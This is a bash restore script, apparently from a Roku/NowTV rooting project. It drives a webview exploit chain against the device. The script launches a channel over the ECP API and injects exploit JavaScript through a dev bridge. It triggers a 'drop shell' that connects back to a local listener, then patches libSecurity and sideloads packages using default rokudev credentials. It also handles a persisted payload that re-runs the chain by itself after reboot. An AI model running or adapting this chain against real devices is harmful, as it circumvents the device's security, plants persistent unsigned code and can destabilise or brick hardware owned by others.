#!/bin/bash
# Re-enable a sideloaded channel after a reboot, optionally deploying the store.
#   usage: ./restore.sh [package.zip|name-in-appstore] [device-ip]
# Runs the webview root chain, re-applies the libSecurity patch and re-installs
# the stored package on the device's dev web server (:80).
#
# Env:
#   STORE_ZIP     local zip of appstore/store to deploy (see deploy.sh)
#   STORE_GATED   gated BBC Sounds 581836 persistence package (optional)
#   STORE_DESC    matching desc_cache.json.gz for the gated package (optional)
#   WEBVIEW_DIR   path to the webview repo (default ../webview)
#   DEVICE_IP     NowTV/Roku IP (default: config.jsonc device.ip, else SSDP)
set -u
AP=$(cd "$(dirname "$0")" && pwd)
WEBVIEW_DIR=${WEBVIEW_DIR:-$AP/../webview}
DEVNET="python3 $WEBVIEW_DIR/tools/devnet.py"
DEV=${DEVICE_IP:-${2:-}}
[ -n "$DEV" ] || DEV=$($DEVNET device 2>/dev/null || true)
[ -n "$DEV" ] || { echo "no device IP (pass it, set DEVICE_IP, or set device.ip in config.jsonc)"; exit 1; }
APP=$($DEVNET cfg device.launchApp 2>/dev/null || true)
PKG=${1:-}
if [ -n "$PKG" ]; then
  [ -f "$PKG" ] || PKG="$AP/$PKG"
  if [ ! -f "$PKG" ]; then echo "package not found: $1"; exit 1; fi
  echo "== package: $PKG"
fi

for i in $(seq 1 30); do
  [ "$(curl -s -m3 -o /dev/null -w '%{http_code}' http://$DEV:8060/query/device-info)" = 200 ] && break
  sleep 2
done

if [ -n "$APP" ]; then
  echo "== launching channel $APP"
  for n in 1 2 3 4 5; do
    curl -s -m5 -X POST -o /dev/null http://$DEV:8060/launch/$APP
    sleep 4
    [ "$(curl -s -m5 http://$DEV:8060/query/active-app | grep -c $APP)" = 1 ] && break
  done
else
  echo "== device.launchApp is empty: open the target app on the TV now"
fi

cd "$WEBVIEW_DIR" || exit 1
echo "== waiting for dev bridge"
tries=5
[ -n "$APP" ] || tries=30
ok=0
for i in $(seq 1 $tries); do
  out=$(timeout 8 node tools/jsrun.mjs '(function(){return "ping"})()' 3000 2>/dev/null || true)
  if echo "$out" | grep -q '"value":"ping"'; then ok=1; break; fi
  sleep 3
done
if [ $ok != 1 ]; then
  # A device that already has the persisted gated BBC Sounds package
  # (persist:/poc_local=1) serves its LOCAL poc.html instead of the PC page,
  # so the dev bridge never comes up: the device runs the PC-free chain by
  # itself (patch6 -> setup.sh -> devweb mongoose :80 -> install_store).  Wait
  # for that chain's devweb server and report its result instead of hanging.
  # The chain occasionally trips the device watchdog (reboot), so wait for ECP
  # to come back, relaunch the channel when it is not foreground, and retry.
  echo "== no PC dev bridge: device is persisted, waiting for its PC-free chain"
  APPID=${APP:-581836}
  devweb_up=0
  attempt=0
  while [ $attempt -lt 4 ] && [ $devweb_up = 0 ]; do
    attempt=$((attempt + 1))
    up=0
    for i in $(seq 1 30); do
      if [ "$(curl -s -m 3 -o /dev/null -w '%{http_code}' \
          "http://$DEV:8060/query/device-info" 2>/dev/null)" = 200 ]; then
        up=1; break
      fi
      sleep 2
    done
    if [ $up = 0 ]; then
      echo "== device not answering ECP (attempt $attempt)"
      continue
    fi
    relaunched=0
    for i in $(seq 1 45); do
      if curl -s -m 3 --digest -u rokudev:rokudev -o /dev/null \
          "http://$DEV/nvram/appstore/run/setup.log" 2>/dev/null; then
        devweb_up=1; break
      fi
      if [ $relaunched = 0 ] && [ $i -ge 8 ]; then
        act=$(curl -s -m 3 "http://$DEV:8060/query/active-app" 2>/dev/null |
          sed -n 's:.*<app id="\([^"]*\)".*:\1:p' | head -1)
        if [ -n "$act" ] && [ "$act" != "$APPID" ]; then
          echo "== relaunching channel $APPID (foreground: $act)"
          curl -s -m 8 -o /dev/null -X POST \
            "http://$DEV:8060/launch/$APPID" 2>/dev/null
          relaunched=1
        fi
      fi
      sleep 2
    done
    if [ $devweb_up = 0 ]; then
      echo "== PC-free chain not up yet (attempt $attempt)"
      # If the channel is not foreground (e.g. the chain ended or the device
      # rebooted), relaunch it for the next attempt.
      act=$(curl -s -m 3 "http://$DEV:8060/query/active-app" 2>/dev/null |
        sed -n 's:.*<app id="\([^"]*\)".*:\1:p' | head -1)
      if [ -n "$act" ] && [ "$act" != "$APPID" ]; then
        curl -s -m 8 -o /dev/null -X POST \
          "http://$DEV:8060/launch/$APPID" 2>/dev/null
      fi
    fi
  done
  if [ $devweb_up = 1 ]; then
    tok=$(curl -s -m 3 --digest -u rokudev:rokudev \
      "http://$DEV/nvram/appstore/token" 2>/dev/null | tr -d '\r\n')
    echo "== device ran its PC-free chain (persisted BBC Sounds)"
    echo "== store UI: http://$DEV:18080/  token: ${tok:-unknown}"
    echo "== setup.log:"
    curl -s -m 3 --digest -u rokudev:rokudev \
      "http://$DEV/nvram/appstore/run/setup.log" 2>/dev/null | tail -25
    echo "== install.log:"
    curl -s -m 3 --digest -u rokudev:rokudev \
      "http://$DEV/nvram/appstore/run/install.log" 2>/dev/null | tail -8
    exit 0
  fi
  echo "bridge not up and the device's devweb :80 never came up"
  exit 1
fi

echo "== installing harness"
timeout 20 node tools/jsrun.mjs "$(cat exploit/harness.js)" 15000 2>/dev/null | head -c 160; echo

echo "== starting root/patch listener"
TMP=$(mktemp -d /tmp/restore.XXXXXX)
ROOT_LOG=$TMP/root.log
INSTALL_HTML=$TMP/install.html
echo "== log: $ROOT_LOG"
EXTRA=""
[ -n "${STORE_ZIP:-}" ] && EXTRA="$STORE_ZIP:/tmp/own/store.zip"
[ -n "${STORE_GATED:-}" ] && [ -f "$STORE_GATED" ] &&
  EXTRA="$EXTRA $STORE_GATED:/tmp/own/581836-gated.zip"
[ -n "${STORE_DESC:-}" ] && [ -f "$STORE_DESC" ] &&
  EXTRA="$EXTRA $STORE_DESC:/tmp/own/desc-patched.gz"
DEVICE_IP="$DEV" python3 tools/root_patch.py "$AP/patchonly.sh" $EXTRA > "$ROOT_LOG" 2>&1 &
RP=$!
# root_patch keeps listening for the next drop shell.  Free the drop/:5566
# ports when this deploy is done, unless the caller (setup.sh) reuses the listener.
if [ "${KEEP_ROOT_LISTENER:-0}" != 1 ]; then
  trap 'kill "$RP" 2>/dev/null' EXIT INT TERM
fi
sleep 1

echo "== triggering drop shell"
timeout 15 node tools/jsrun.mjs "$(cat exploit/root.js)" 8000 >/dev/null 2>&1

echo "== waiting for patch"
for i in $(seq 1 90); do
  grep -q 'RECON-DONE' "$ROOT_LOG" 2>/dev/null && break
  kill -0 $RP 2>/dev/null || break
  sleep 2
done
tail -40 "$ROOT_LOG"

if [ -n "$PKG" ]; then
echo "== installing package"
curl -s --digest -u rokudev:rokudev -m 120 -H "Expect:" \
  -F "mysubmit=Install" -F "archive=@$PKG" \
  http://$DEV/plugin_install -o "$INSTALL_HTML" -w "http %{http_code}\n"
python3 - "$INSTALL_HTML" <<'PY'
import re, sys
s=open(sys.argv[1],'rb').read().decode('latin1')
s=re.sub(r'<script.*?</script>','',s,flags=re.S)
t=re.sub(r'<[^>]+>',' ',s); t=re.sub(r'\s+',' ',t)
print(t[:500])
PY
fi
